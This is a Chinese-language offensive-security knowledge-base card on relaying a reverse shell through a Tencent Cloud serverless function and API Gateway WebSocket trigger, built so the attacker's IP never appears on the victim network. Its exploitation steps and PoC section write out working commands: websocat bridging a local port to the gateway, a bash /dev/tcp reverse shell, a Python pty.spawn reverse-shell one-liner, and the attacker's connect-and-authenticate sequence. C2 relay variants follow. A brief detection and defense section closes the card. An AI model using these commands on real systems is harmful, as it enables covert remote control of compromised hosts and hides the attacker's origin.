---
id: cloud-serverless-apigw-websocket-reverse-shell-relay
title: 云函数 API 网关 WebSocket 消息中转反弹 shell：websocat 桥接 TCP，双端 ConnectionID 用数据库配对
type: scenario
domain: cloud
path: cloud/serverless
technique: serverless-websocket-reverse-shell-relay
tags:
- serverless
- scf
- websocket
- apigateway
- reverse-shell
- websocat
- relay
- c2
cve: []
severity: medium
confidence: medium
status: verified
created: '2026-11-17'
updated: '2026-11-17'
verification:
  verified_by: verifier-V917
  verified_at: '2026-11-17T18:18:41+08:00'
  notes: 已对照原文 9001 与全部 16 图核对：图10 腾讯云 WebSocket 生命周期（连接建立/数据上行/数据下行/客户端断开/服务端断开）支撑连接与消息事件触发函数的机制描述；图14 架构为 Client<->API网关<->Cloud Function<->Database，受害侧 Target TCP Listener+Vulnerable Service 反向 shell；图15 受害机 websocat -E --text tcp-l:127.0.0.1:53211 ws://...apigw.tencentcs.com 加 python pty.spawn；图16 攻击端 websocat 连同一网关、auth 后 whoami 得 root，终局效果已打通。ConnectionID 存数据库配对、未认证消息只发给已认证连接均与原文一致。属可复用架构手法（网关 ws 触发器+无状态函数+连接ID映射），原文为 2021 腾讯云 SCF+API 网关环境，卡内已注明并标 medium；与 pentest-c2-tencent-scf-apigw-reverse-proxy-cs-profile（HTTP 反代 C2）机制不同。PoC 未复跑。
url: /docs/cloud/serverless/cloud-serverless-apigw-websocket-reverse-shell-relay/
draft: false
kb_aliases:
- 云函数反弹 shell
- API 网关 WebSocket 中转
- websocat 云函数
- SCFProxy 反弹 shell
- ws 反弹 shell 中转
- serverless reverse shell relay
---

## 一句话结论

云函数 API 网关的 WebSocket 触发器会在每次消息到达时调用函数：攻击者与受害主机各自向网关建立一条 ws 连接，云函数用数据库保存两端的 ConnectionID 并互相转发消息，受害主机上再用 websocat 把本地 TCP 端口桥接到 ws，即可让 bash 反弹 shell 经云函数中转，攻击者不暴露自己的 IP，也无需受害机能直连攻击者。

## 原理

- 腾讯云 API 网关提供 WebSocket 触发器：客户端连上网关后，连接建立、消息上行/下行、断开都会触发对应的云函数执行；网关持有连接，云函数本身无状态。
- 反弹 shell 的本质是受害机主动发起一条可双向传输的通道。受害机执行 `bash -i >& /dev/tcp/127.0.0.1/8088 0>&1` 会把 stdin/stdout/stderr 全部接到某个监听端口；若该端口由 websocat 监听并转发到 ws 网关，shell 数据就进入云函数中转链路。
- websocat 的 `tcp-l:127.0.0.1:<port> ws://<apigw>` 模式把本地 TCP 监听与 WebSocket 客户端桥接：来自 bash 的字节流被封装为 ws 文本/二进制消息发往网关；网关触发云函数把消息转发给攻击者的 ws 连接，反之亦然。
- 云函数无状态，无法自己保存“谁和谁是一对”。因此需要一个数据库（如 Redis/MySQL）记录 ConnectionID：受害机连接用一个标识（如 secret/用户名）注册，攻击者连接后查询同一标识对应的 ConnectionID，函数把双方的消息定向转发。
- 为什么用两层 WebSocket：受害机出网只放行 80/443 时，ws/wss 走 API 网关域名即可穿透；攻击者侧同样用 ws 连接网关，双方都只与云厂商域名通信，目标网络里不出现任何攻击者地址。
- 网关的 ws 地址是公网可调的，原文在服务端增加了认证：未认证连接发送的消息只会发给已认证的连接，避免被陌生人接管 shell。

## 触发条件

- 能注册云函数平台并使用 API 网关 WebSocket 触发器（原文为腾讯云 API 网关 + SCF）。
- 受害主机能出网访问 API 网关域名（80/443），并能上传或远程下载 websocat 二进制。
- 有一个云数据库（或可存放连接状态的服务）保存 ConnectionID 映射。
- 受害主机可执行反弹 shell 命令（bash/python 等）。

## 利用步骤

1. 在云函数中实现 WebSocket 事件处理：连接建立时记录 ConnectionID；收到消息时按数据库中的映射把消息转发给对端连接的推送接口；断开时清理映射。
2. 在 API 网关创建 WebSocket 类型的 API 并发布，得到 `ws://<service-id>.<region>.apigw.tencentcs.com/<path>` 形式的入口。
3. 受害主机上传 websocat（或远程下载），执行 `websocat -E --text tcp-l:127.0.0.1:12345 ws://<apigateway>`，把本地 12345 端口桥接到网关。
4. 受害主机触发反弹 shell：`bash -i >& /dev/tcp/127.0.0.1/12345 0>&1`（或 python pty.spawn 一行命令），shell 的 IO 进入 ws 链路。
5. 攻击者本地用 websocat 或脚本连接同一网关 ws 地址，完成认证后即可输入命令，回显经云函数中转返回。

## PoC

```bash
# 受害主机：TCP 桥接到云函数 WebSocket 网关
websocat -E --text tcp-l:127.0.0.1:12345 ws://<service-id>.<region>.apigw.tencentcs.com/<path>

# 受害主机：反弹 shell 到本地被 websocat 占用的端口
bash -i >& /dev/tcp/127.0.0.1/12345 0>&1

# 或 python 一行：连本地端口并把 stdio 交给 pty
python -c 'import socket,subprocess,os,pty;s=socket.socket();s.connect(("127.0.0.1",12345));os.dup2(s.fileno(),0);os.dup2(s.fileno(),1);os.dup2(s.fileno(),2);pty.spawn("bash")'
```

```text
# 攻击者：连接同一网关，认证后发命令
./websocat ws://<service-id>.<region>.apigw.tencentcs.com/<path>
auth <secret>
whoami
```

## 变体与关联

- 变体：SCFProxy 实现了该模式并对 ws 消息做认证与连接配对；同一套网关还可做 HTTP 反向代理（见 [[pentest-c2-tencent-scf-apigw-reverse-proxy-cs-profile]]）或出网 IP 池（见 [[cloud-serverless-function-url-mitmproxy-egress-ip-rotation]]）。
- 变体：受害机可用任意支持 ws 的客户端替代 websocat；wss 走 443 时目标网络更难识别。
- 关联：[[cloud-serverless-scf-socks5-vps-reverse-bridge]]（同一云函数桥梁思路的 TCP 代理版本）、[[pentest-c2-tencent-scf-apigw-reverse-proxy-cs-profile]]（云函数反代 C2）。
- 边界：每次消息都触发函数调用，按量计费且高频交互有延迟；需要云数据库保存连接状态；网关 ws 地址暴露且无认证时容易被他人接管；平台若下线 WebSocket 触发器或限制 ws 消息长度，链路受影响。

## 检测与防御

- 检测：受害主机出现 websocat 进程与 `tcp-l:... ws://...` 命令行；出站到云厂商 API 网关域名的长连接；bash 的 `/dev/tcp` 反弹命令或 python pty.spawn 特征。
- 检测（云侧）：函数被高频调用且事件类型集中在 ws 消息、函数向同一网关推送消息的行为异常。
- 防御：主机侧 EDR 监控 websocat/反弹 shell 命令行；网络侧限制非业务云域名出站；云平台对匿名 ws 入口强制鉴权与频控。
